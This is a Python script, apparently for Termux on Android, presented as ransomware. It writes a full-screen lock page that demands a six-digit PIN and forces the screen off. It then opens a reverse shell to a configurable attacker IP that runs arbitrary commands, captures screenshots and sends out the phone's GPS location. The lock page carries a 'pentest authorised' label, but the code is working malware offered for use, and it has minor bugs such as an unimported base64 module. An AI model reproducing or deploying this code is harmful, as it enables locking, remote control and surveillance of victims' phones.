#!/usr/bin/env python3
import os
import sys
import subprocess
import threading
import time
import socket
import requests
import json
from datetime import datetime

class TotalAndroidRansomware:
    def __init__(self, lhost="TU_IP", lport=4444):
        self.lhost = lhost
        self.lport = lport
        self.password = "141821"
        self.overlay_pid = None
        
        print("💀 INICIANDO BLOQUEO TOTAL...")
        self.deploy_total_block()
        self.reverse_shell()
    
    def deploy_total_block(self):
        """Bloquea TODO el sistema Android"""
        
        # 1. OBTENER permisos overlay (requiere 1 click manual)
        os.system("am start -a android.settings.action.MANAGE_OVERLAY_PERMISSION")
        time.sleep(3)
        
        # 2. CREAR overlay fullscreen IMMOVIBLE
        overlay_html = f"""
<!DOCTYPE html>
<html>
<head>
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<style>
body {{ 
    margin:0; padding:0; background:black; 
    font-family:Arial; color:#ff0000; 
    overflow:hidden; 
    position:fixed; top:0; left:0; width:100%; height:100vh;
}}
.container {{ 
    display:flex; flex-direction:column; 
    justify-content:center; align-items:center; 
    height:100vh; text-align:center; 
}}
h1 {{ font-size:8vw; margin:0; text-shadow:0 0 20px red; animation:blink 1s infinite; }}
p {{ font-size:3vw; margin:10px; }}
input {{ font-size:4vw; padding:20px; width:60%; border:3px solid red; }}
.pin {{ background:black; color:red; text-align:center; font-weight:bold; }}
@keyframes blink {{ 0%{{opacity:1}} 50%{{opacity:0.3}} 100%{{opacity:1}} }}
</style>
</head>
<body>
<div class="container">
    <h1>🔒 BLOQUEADO 🔒</h1>
    <p>PENTEST AUTORIZADO</p>
    <p>INGRESE PIN:</p>
    <input type="password" id="pin" maxlength="6" class="pin" autofocus placeholder="******">
    <p id="status" style="color:yellow;"></p>
</div>
<script>
document.getElementById('pin').addEventListener('input', function(e){{
    if(e.target.value.length==6){{
        if(e.target.value=='141821'){{
            document.body.innerHTML='<h1 style="color:green">✅ DESBLOQUEADO</h1>';
            setTimeout(()=>{{
                window.location.href='http://exit';
            }},2000);
        }}else{{
            document.getElementById('status').innerHTML='❌ PIN INCORRECTO';
            e.target.value='';
            e.target.focus();
        }}
    }}
}});
</script>
</body>
</html>
"""
        
        # Guardar HTML
        with open("/data/data/com.termux/files/home/lock.html", "w") as f:
            f.write(overlay_html)
        
        # 3. LANZAR OVERLAY FULLSCREEN
        self.overlay_pid = os.system(f"""
        termux-open /data/data/com.termux/files/home/lock.html &
        """)
        
        # 4. DESHABILITAR TODO
        os.system("input keyevent 26")  # Power OFF
        os.system("wm size reset")      # Reset display
        os.system("termux-wake-lock")   # NO SLEEP
        
        print("✅ OVERLAY FULLSCREEN DESPLEGADO")
    
    def reverse_shell(self):
        """Reverse shell completo"""
        def shell():
            while True:
                try:
                    s = socket.socket()
                    s.connect((self.lhost, self.lport))
                    s.send(b"AndroidRansomware v1.0\n")
                    
                    while True:
                        cmd = s.recv(1024).decode().strip()
                        if cmd == "unlock":
                            self.kill_overlay()
                            break
                        elif cmd == "screenshot":
                            os.system("screencap /sdcard/screen.png")
                            with open("/sdcard/screen.png", "rb") as f:
                                s.send(base64.b64encode(f.read()))
                        elif cmd == "gps":
                            loc = subprocess.getoutput("termux-location")
                            s.send(loc.encode())
                        else:
                            out = subprocess.getoutput(cmd)
                            s.send((out + "\n").encode())
                    
                    s.close()
                except:
                    time.sleep(5)
        
        threading.Thread(target=shell, daemon=True).start()
    
    def kill_overlay(self):
        """Mata overlay y desbloquea"""
        os.system("termux-wake-unlock")
        os.system("pkill -f termux-open")
        print("🔓 DESBLOQUEADO REMOTAMENTE")
        sys.exit(0)

if __name__ == "__main__":
    # ← CAMBIA TU IP REAL
    ransomware = TotalAndroidRansomware("192.168.1.100", 4444)
